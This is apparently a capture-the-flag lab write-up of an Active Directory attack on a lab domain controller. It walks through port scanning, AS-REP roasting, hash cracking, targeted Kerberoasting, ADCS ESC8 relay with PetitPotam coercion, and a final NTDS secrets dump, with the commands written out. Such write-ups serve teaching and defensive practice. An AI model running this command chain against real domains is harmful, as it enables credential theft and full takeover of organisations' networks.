# ShadowGate
*lab link:* https://www.hacksmarter.org/courses/e7586073-d447-41db-8f8e-6bd22576556d/

# Enumeration

 Rustscan for open port: 
```shell
rustscan -a 10.0.19.71 -g -- -Pn
10.0.19.71 -> [53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49669,49667,60120,60258,60268,60284,60297,60314]
```

Nmap port scan: 
```shell
sudo nmap -sTCV -Pn -open -T4 10.0.19.71 -p 53,80,88,135,139,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49669,49667,60120,60258,60268,60284,60297,60314

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-07-23 01:34:21Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Not valid before: 2026-01-15T01:10:24
|_Not valid after:  2027-01-15T01:10:24
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Not valid before: 2026-01-15T01:10:24
|_Not valid after:  2027-01-15T01:10:24
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Not valid before: 2026-01-15T01:10:24
|_Not valid after:  2027-01-15T01:10:24
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: shadow.gate, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.shadow.gate
| Not valid before: 2026-01-15T01:10:24
|_Not valid after:  2027-01-15T01:10:24
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC01.shadow.gate
| Not valid before: 2026-07-22T01:27:52
|_Not valid after:  2027-01-21T01:27:52
| rdp-ntlm-info: 
|   Target_Name: SHADOW
|   NetBIOS_Domain_Name: SHADOW
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: shadow.gate
|   DNS_Computer_Name: DC01.shadow.gate
|   DNS_Tree_Name: shadow.gate
|   Product_Version: 10.0.20348
|_  System_Time: 2026-07-23T01:35:10+00:00
|_ssl-date: 2026-07-23T01:35:50+00:00; -1s from scanner time.
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49669/tcp open  msrpc         Microsoft Windows RPC
60120/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
60258/tcp open  msrpc         Microsoft Windows RPC
60268/tcp open  msrpc         Microsoft Windows RPC
60284/tcp open  msrpc         Microsoft Windows RPC
60297/tcp open  msrpc         Microsoft Windows RPC
60314/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
```

*observation: 
*  DC ports and services with interesting HTTP service on port 80
* UDP Scan did not provide interesting results.
* We can now configure our machine /ect/hosts file with domain and hostname from SSL-CERT information
  ![[Pasted image 20260722224729.png]]
# Web Enumaration

Nothing interesting found using Feroxbuster other that it's an ASPNET server running.
```bash
feroxbuster --url http://shadow.gate -w ~/tools/wordlist/big2_ah9bf3.txt -C 404
```
![[Pasted image 20260722224943.png]]

# SMB enumeration

"Guest" is disabled and no shares could be enumerated with Anonymous.
![[Pasted image 20260722225156.png]]
But enumerating domain users was a success.
![[Pasted image 20260722225303.png]]![[Pasted image 20260722225326.png]]

# ASREPRoasting

Since we have a liste of valid user, we could try ASREPRoasting using Netexec.
![[Pasted image 20260722225546.png]]
and we got a user hash.

# Cracking the hash

Cracking the hash using Hashcat:
```shell
hashcat -a 0 hash.asrep ~/tools/wordlist/rockyouAH9BF3.txt
```
![[Pasted image 20260722225913.png]]

hash Cracked!

first, creds validation:
![[Pasted image 20260722230104.png]]
It's valid and we have an unusual share that this user can read. Not gonna look into for now.

# AD Objects mapping and result analysis

using Netexec with Bloodhound feature:
![[Pasted image 20260722230424.png]]


the used user have GeniricWrite on a second one 
![[Pasted image 20260722230536.png]]
And the second user is a member of ADCS-READER group
![[Pasted image 20260722230818.png]]
# Targeted Kerberoast

GenerikWhrite of J user on B user could be exploited using.[targetedKerberoast.py](https://github.com/ShutdownRepo/targetedKerberoast/blob/main/targetedKerberoast.py "targetedKerberoast.py")
![[Pasted image 20260722231226.png]]

which give as B hash.
```bash
  python3 targetedKerberoast.py -v -d 'shadow.gate' -u 'j...' -p '<password>'
```
![[Pasted image 20260723130158.png]]

cracking it with Hashcat was successful:
```bash
hashcat -a 0 kerb.hash ~/tools/wordlist/rockyouAH9BF3.txt 
```
![[Pasted image 20260723130503.png]]
and creds are valide.
![[Pasted image 20260723130742.png]]

# ADCS Abuse
since B user is member ADCS-READER group, we will try to find vulnerable templates using Certipy.
```bash
certipy-ad find -u 'b...@shadow.gate' -p <password> -dc-ip 10.0.19.71
```

and we can see an ESC8 vulnerability.
![[Pasted image 20260723151159.png]]

So, the exploit is to abuse Web Enrollment and too do so, we need to:
1. captures and relays NTLM using Ntlmrelayx:
   ```bash
   impacket-ntlmrelayx -t http://DC01.shadow.gate/certsrv/certfnsh.asp -smb2support --adcs --template DomainController
   ```
   ![[Pasted image 20260723133756.png]]
2. coerce with PetitPotam.py:
   ```bash
   python3 PetitPotam.py -u b... -p <password> -d shadow.gate <listener_IP> 10.0.19.71
   ```

*Result:*
after executing PetitPotam.py, we got a certificate (.pfx) written in the working folder.
![[Pasted image 20260723134818.png]]
![[Pasted image 20260723134914.png]]

Next step, in order to get DC01$ machine hash, we need to authenticate with created pfx file by using Certipy:
```bash
certipy-ad auth -pfx DC01.shadow.gate.pfx -dc-ip 10.0.19.71
```

And we got it!
![[Pasted image 20260723135253.png]]

Finally, by using cashed TGT or NT hash, we can dumps NTDS secrets using Secretsdump.py.
```bash
KRB5CCNAME=dc01.ccache impacket-secretsdump -k -no-pass DC01.shadow.gate -just-dc
```
![[Pasted image 20260723135640.png]]

---
*References and tools:*
https://orange-cyberdefense.github.io/ocd-mindmaps/img/mindmap_ad_dark_classic_2025.03.excalidraw.svg
https://github.com/ShutdownRepo/targetedKerberoast
https://github.com/topotam/PetitPotam
https://ring0shady.github.io/posts/adcs-complete-attack-guide/#esc8--ntlm-relay-to-ad-cs-http-endpoints

---


Happy Hunting!